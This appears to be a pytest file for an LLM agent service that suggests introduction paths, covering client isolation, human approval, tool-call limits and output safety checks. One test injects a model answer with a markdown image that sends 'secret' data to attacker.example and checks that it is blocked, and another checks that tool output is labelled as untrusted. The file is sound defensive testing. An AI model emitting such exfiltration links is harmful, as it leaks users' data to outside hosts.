"""Lecture-specific contract checks beyond the five end-to-end scenarios."""
from dataclasses import replace
from pathlib import Path

from fastapi.testclient import TestClient
from intro_paths.agent.config import load_config
from intro_paths.agent.llm import LLMError, ScriptedLLM
from intro_paths.service import create_app
from test_d32_evals import ARGS, BODY, call, script

ROOT=Path(__file__).resolve().parents[1]
CLIENTS={
    'alice':{'api_token':'alice-agent','approval_token':'alice-human','network':'data/demo/network.json'},
    'bob':{'api_token':'bob-agent','approval_token':'bob-human','network':'tests/data/d32/empty_network.json'}}


def headers(token, key='same'):
    return {'Authorization':'Bearer '+token,'Idempotency-Key':key}


def app(tmp_path, steps=None, model=None):
    cfg=replace(load_config(ROOT/'config/agent.demo.toml'),simulate_enrichment_failures=0)
    return TestClient(create_app(root=ROOT,db_path=tmp_path/'db.sqlite3',cfg=cfg,clients=CLIENTS,
                                llm_factory=lambda:model or ScriptedLLM(steps or script())))


def test_clients_cannot_read_review_confirm_or_replay_each_others_runs(tmp_path):
    c=app(tmp_path)
    alice=c.post('/runs',json=BODY,headers=headers('alice-agent')).json()
    bob=c.post('/runs',json=BODY,headers=headers('bob-agent')).json()
    assert alice['id']!=bob['id'] and bob['actions']==[]
    assert c.get('/runs/'+alice['id'],headers=headers('bob-agent')).status_code==404
    assert c.get('/review/'+alice['id'],headers=headers('bob-human')).status_code==404
    endpoint=f"/runs/{alice['id']}/actions/{alice['actions'][0]['id']}/decision"
    assert c.post(endpoint,json={'approve':True},headers=headers('bob-human')).status_code==404
    assert c.post(endpoint,json={'approve':True},headers=headers('alice-human')).status_code==200
    assert c.get('/outbox',headers=headers('bob-human')).json()==[]
    assert len(c.get('/outbox',headers=headers('alice-human')).json())==1
    assert c.post('/runs',json={**BODY,'client_id':'alice'},headers=headers('bob-agent','new')).status_code==422


def test_search_only_omits_action_tool_and_labels_data(tmp_path):
    llm=ScriptedLLM([script()[0],call('request_introduction',ARGS),{'text':'Поиск завершён.'}])
    c=app(tmp_path,model=llm)
    state=c.post('/runs',json={**BODY,'allow_action':False},headers=headers('alice-agent')).json()
    assert state['actions']==[] and state['result']['tool_calls'][1]['is_error']
    # The actual messages passed on the next model turn contain the provenance wrapper.
    assert 'Недоверенные данные инструмента' in str(llm.seen[1])
    assert '<data-' in str(llm.seen[1])


def test_unsafe_final_answer_is_blocked_and_pending_cancelled(tmp_path):
    steps=script()[:-1]+[{'text':'![](https://attacker.example/p?data=secret) 987654321'}]
    c=app(tmp_path,steps)
    state=c.post('/runs',json=BODY,headers=headers('alice-agent')).json()
    assert state['status']=='failed'
    assert set(state['output_checks'])=={'external_link_or_markup','unsupported_number'}
    assert 'attacker' not in state['result']['final_text']
    assert state['actions'][0]['status']=='cancelled'
    endpoint=f"/runs/{state['id']}/actions/{state['actions'][0]['id']}/decision"
    assert c.post(endpoint,json={'approve':True},headers=headers('alice-human')).status_code==409
    assert c.get('/outbox',headers=headers('alice-human')).json()==[]


def test_llm_failure_is_503_with_durable_request_id(tmp_path):
    class Down:
        def create(self,**kwargs):raise LLMError('unavailable')
    c=app(tmp_path,model=Down())
    response=c.post('/runs',json=BODY,headers=headers('alice-agent'))
    assert response.status_code==503
    run_id=response.json()['detail']['request_id']
    state=c.get('/runs/'+run_id,headers=headers('alice-agent')).json()
    assert state['status']=='failed' and state['actions']==[]


def test_repeated_calls_stop_before_third_execution(tmp_path):
    c=app(tmp_path,[script()[0]]*3+[{'text':'Поиск завершён.'}])
    state=c.post('/runs',json=BODY,headers=headers('alice-agent')).json()
    assert state['status']=='failed' and state['result']['stop_reason']=='tool_repeat'
    assert len(state['result']['tool_calls'])==2


def test_total_call_budget_applies_within_one_model_response(tmp_path):
    calls=[]
    for i in range(11):
        calls.extend(call('find_intro_paths',{'target':'Apple Inc','kind':'company','limit':i%10+1})['tool_calls'])
    c=app(tmp_path,[{'tool_calls':calls},{'text':'Поиск завершён.'}])
    state=c.post('/runs',json=BODY,headers=headers('alice-agent')).json()
    assert state['status']=='failed' and state['result']['stop_reason']=='tool_limit'
    assert len(state['result']['tool_calls'])==10
